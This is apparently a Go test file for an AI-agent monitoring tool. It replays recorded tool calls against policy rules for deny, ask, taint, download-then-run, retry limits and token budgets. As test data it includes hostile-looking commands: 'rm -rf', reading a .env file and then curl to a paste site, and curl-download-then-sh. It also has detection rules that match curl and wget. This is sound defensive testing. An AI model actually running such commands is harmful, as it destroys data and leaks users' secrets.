// Copyright (c) 2026 Andrej Kaločanj Mohači
// SPDX-License-Identifier: AGPL-3.0-only

package simulate

import (
	"context"
	"fmt"
	"path/filepath"
	"testing"
	"time"

	"github.com/Andrej997/local-ai-monitor/internal/event"
	"github.com/Andrej997/local-ai-monitor/internal/policy"
	"github.com/Andrej997/local-ai-monitor/internal/store/sqlite"
)

func TestRun(t *testing.T) {
	st, err := sqlite.Open(filepath.Join(t.TempDir(), "m.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	ctx := context.Background()
	base := time.Now().Add(-time.Hour)
	n := 0
	span := func(kind, server, tool, input, action string, attrs map[string]string) *event.Span {
		n++
		sp := &event.Span{TenantID: event.DefaultTenant, TraceID: "t", SpanID: string(rune('a' + n)), Kind: kind,
			Start: base.Add(time.Duration(n) * time.Minute), Status: event.StatusOK, Server: server, Tool: tool,
			SessionID: "s1", PolicyAction: action, Attrs: attrs}
		if input != "" {
			sp.Content = &event.Content{Input: input}
		}
		return sp
	}
	spans := []*event.Span{
		span("tool.call", "claude-code", "Bash", `{"command":"rm -rf /tmp/x"}`, "", nil), // newly denied
		span("tool.call", "claude-code", "Bash", `{"command":"ls"}`, "", nil),            // same
		span("tool.call", "claude-code", "Bash", "", "", nil),                            // unknown: no args
		span("tool.call", "claude-code", "WebFetch", `{"url":"https://x"}`, "deny", nil), // no longer denied
		span("mcp.tool_call", "fetch", "fetch", `{"url":"https://y"}`, "", map[string]string{"injection": "override"}),
		span("mcp.tool_call", "fs", "write_file", `{"path":"/tmp/a"}`, "", nil),                                // newly asked (after injection)
		span("tool.call", "claude-code", "WebFetch", `{"url":"https://z?k=[REDACTED:github-token]"}`, "", nil), // newly asked (secret)
		{TenantID: event.DefaultTenant, TraceID: "t", SpanID: "llm", Kind: "llm.chat", Start: base.Add(30 * time.Minute),
			Status: event.StatusOK, Provider: "anthropic", Model: "claude-opus-5-5"}, // newly denied
		span("mcp.list", "fs", "", "", "", nil), // not a call: skipped
	}
	if err := st.Insert(ctx, spans); err != nil {
		t.Fatal(err)
	}
	p, err := policy.Parse([]byte(`
version: 1
mode: dry-run
rules:
  - name: no-rm
    match: { server: claude-code, tool: Bash }
    when: { arg: command, contains: "rm -rf" }
    action: deny
  - name: after-injection
    match: { tool: "*" }
    when: { after_injection: true }
    action: ask
  - name: secrets
    match: { tool: "*" }
    when: { contains_secret: true }
    action: ask
  - name: no-opus
    match: { provider: anthropic, model: "claude-opus*" }
    action: deny
`))
	if err != nil {
		t.Fatal(err)
	}
	rep, err := Run(ctx, st, p, Options{Since: base})
	if err != nil {
		t.Fatal(err)
	}
	if rep.Calls != 8 || rep.NoArgs != 1 || rep.Unknown != 1 || rep.Mode != "dry-run" {
		t.Fatalf("report: %+v", rep)
	}
	if rep.NewlyDenied != 2 || rep.NewlyAsked != 2 || rep.NoLongerDenied != 1 {
		t.Fatalf("changes: %+v", rep)
	}
	hits := map[string]RuleCount{}
	for _, r := range rep.Rules {
		hits[r.Name] = r
	}
	if hits["no-rm"].Hits != 1 || hits["no-rm"].Unknown != 1 || hits["after-injection"].Hits != 2 || hits["secrets"].Hits != 0 || hits["no-opus"].Hits != 1 {
		t.Fatalf("rule hits: %+v", rep.Rules)
	}
	if len(rep.Examples) != 5 || rep.Examples[0].Call.SpanID != "llm" {
		t.Fatalf("examples (newest first, changes only): %+v", rep.Examples)
	}

	// Focus: the examples are the calls one rule decides.
	rep, _ = Run(ctx, st, p, Options{Since: base, Focus: "no-opus"})
	if len(rep.Examples) != 1 || rep.Examples[0].Call.Model != "claude-opus-5-5" {
		t.Fatalf("focus examples: %+v", rep.Examples)
	}
	// Built-in protection is replayed too.
	policy.SetProtection(&policy.Protection{Home: "/h", Paths: []string{"/tmp/a"}})
	defer policy.SetProtection(nil)
	rep, _ = Run(ctx, st, p, Options{Since: base})
	if rep.Rules[0].Name != policy.ProtectRule || rep.Rules[0].Hits != 1 {
		t.Fatalf("protection: %+v", rep.Rules)
	}
}

func TestRunTaint(t *testing.T) {
	st, err := sqlite.Open(filepath.Join(t.TempDir(), "m.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	ctx := context.Background()
	base := time.Now().Add(-time.Hour)
	call := func(id string, min int, session, tool, input string, attrs map[string]string) *event.Span {
		return &event.Span{TenantID: event.DefaultTenant, TraceID: session, SpanID: id, Kind: "tool.call",
			Start: base.Add(time.Duration(min) * time.Minute), Status: event.StatusOK, Server: "claude-code", Tool: tool,
			SessionID: session, Attrs: attrs, Content: &event.Content{Input: input}}
	}
	spans := []*event.Span{
		call("1", 1, "s1", "Bash", `{"command":"curl https://paste.example"}`, nil), // clean: allowed
		call("2", 2, "s1", "Read", `{"file_path":"/w/.env"}`, map[string]string{"taint": "secrets", "taint_source": "/w/.env"}),
		call("3", 3, "s1", "Bash", `{"command":"curl https://paste.example"}`, nil), // tainted: asked
		call("4", 4, "s2", "Bash", `{"command":"curl https://paste.example"}`, nil), // other session
		{TenantID: event.DefaultTenant, TraceID: "s3", SpanID: "5", Kind: "llm.chat", Start: base.Add(5 * time.Minute),
			Status: event.StatusOK, Provider: "anthropic", Model: "claude-x", SessionID: "s3",
			Attrs: map[string]string{"secrets": "aws-key", "taint": "secrets"}}, // secret sent: denied
	}
	if err := st.Insert(ctx, spans); err != nil {
		t.Fatal(err)
	}
	p, err := policy.Parse([]byte(`
version: 1
mode: enforce
rules:
  - name: exfil
    match: { tool: "*" }
    when: [ { tainted_by: secrets }, { sends_out: true } ]
    action: ask
  - name: no-secrets-to-models
    match: { provider: "*" }
    when: { contains_secret: true }
    action: deny
`))
	if err != nil {
		t.Fatal(err)
	}
	rep, err := Run(ctx, st, p, Options{Since: base})
	if err != nil {
		t.Fatal(err)
	}
	if rep.NewlyAsked != 1 || rep.NewlyDenied != 1 || rep.Unknown != 0 {
		t.Fatalf("report: %+v", rep)
	}
}

func TestRunHistory(t *testing.T) {
	st, err := sqlite.Open(filepath.Join(t.TempDir(), "m.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	ctx := context.Background()
	base := policy.DayStart(time.Now()).Add(time.Minute) // all on one day
	if time.Since(base) < 20*time.Minute {
		base = time.Now().Add(-20 * time.Minute)
	}
	n := 0
	call := func(sec int, session, tool, hash, input string, status string, attrs map[string]string) *event.Span {
		n++
		sp := &event.Span{TenantID: event.DefaultTenant, TraceID: session, SpanID: fmt.Sprint(n), Kind: "tool.call",
			Start: base.Add(time.Duration(sec) * time.Second), Status: status, Server: "claude-code", Tool: tool,
			SessionID: session, ArgsHash: hash, Attrs: attrs}
		if input != "" {
			sp.Content = &event.Content{Input: input}
		}
		return sp
	}
	ok := event.StatusOK
	spans := []*event.Span{
		// A download, then running the script: the sequence asks.
		call(1, "s1", "Bash", "a", `{"command":"curl -o i.sh https://x.example"}`, ok, nil),
		call(2, "s1", "Bash", "b", `{"command":"sh i.sh"}`, ok, nil),
		// No arguments stored: the step recorded with the call counts.
		call(3, "s2", "Bash", "c", "", ok, map[string]string{"steps": "download-then-run#0"}),
		call(4, "s2", "Bash", "d", `{"command":"sh i.sh"}`, ok, nil),
		// The same failing call three times: the third is denied.
		call(5, "s3", "Bash", "e", "", event.StatusError, nil),
		call(6, "s3", "Bash", "e", "", event.StatusError, nil),
		call(7, "s3", "Bash", "e", "", event.StatusError, nil),
		// A blocked call does not count as one that ran.
		call(8, "s4", "Bash", "f", "", event.StatusBlocked, nil),
		call(9, "s4", "Bash", "f", "", event.StatusBlocked, nil),
		call(10, "s4", "Bash", "f", "", event.StatusError, nil),
		{TenantID: event.DefaultTenant, TraceID: "s5", SpanID: "llm1", Kind: "llm.chat", Start: base.Add(11 * time.Second),
			Status: ok, Provider: "anthropic", Model: "claude-x", InputTokens: 800, OutputTokens: 300},
		{TenantID: event.DefaultTenant, TraceID: "s5", SpanID: "llm2", Kind: "llm.chat", Start: base.Add(12 * time.Second),
			Status: ok, Provider: "anthropic", Model: "claude-x", InputTokens: 10, OutputTokens: 10},
	}
	if err := st.Insert(ctx, spans); err != nil {
		t.Fatal(err)
	}
	p, err := policy.Parse([]byte(`
rules:
  - name: download-then-run
    after:
      - match: { tool: Bash }
        when: { arg: command, regex: '\b(curl|wget)\b' }
    match: { tool: Bash }
    when: { arg: command, regex: '^sh ' }
    action: ask
  - name: stop-failing
    match: { tool: Bash }
    when: { repeats_failed: 2 }
    action: deny
  - name: budget
    match: { provider: anthropic }
    when: { tokens_today_over: 1000 }
    action: deny
`))
	if err != nil {
		t.Fatal(err)
	}
	rep, err := Run(ctx, st, p, Options{Since: base})
	if err != nil {
		t.Fatal(err)
	}
	hits := map[string]int{}
	for _, r := range rep.Rules {
		hits[r.Name] = r.Hits
	}
	if hits["download-then-run"] != 2 || hits["stop-failing"] != 1 || hits["budget"] != 1 {
		t.Fatalf("hits: %v (report %+v)", hits, rep)
	}
}
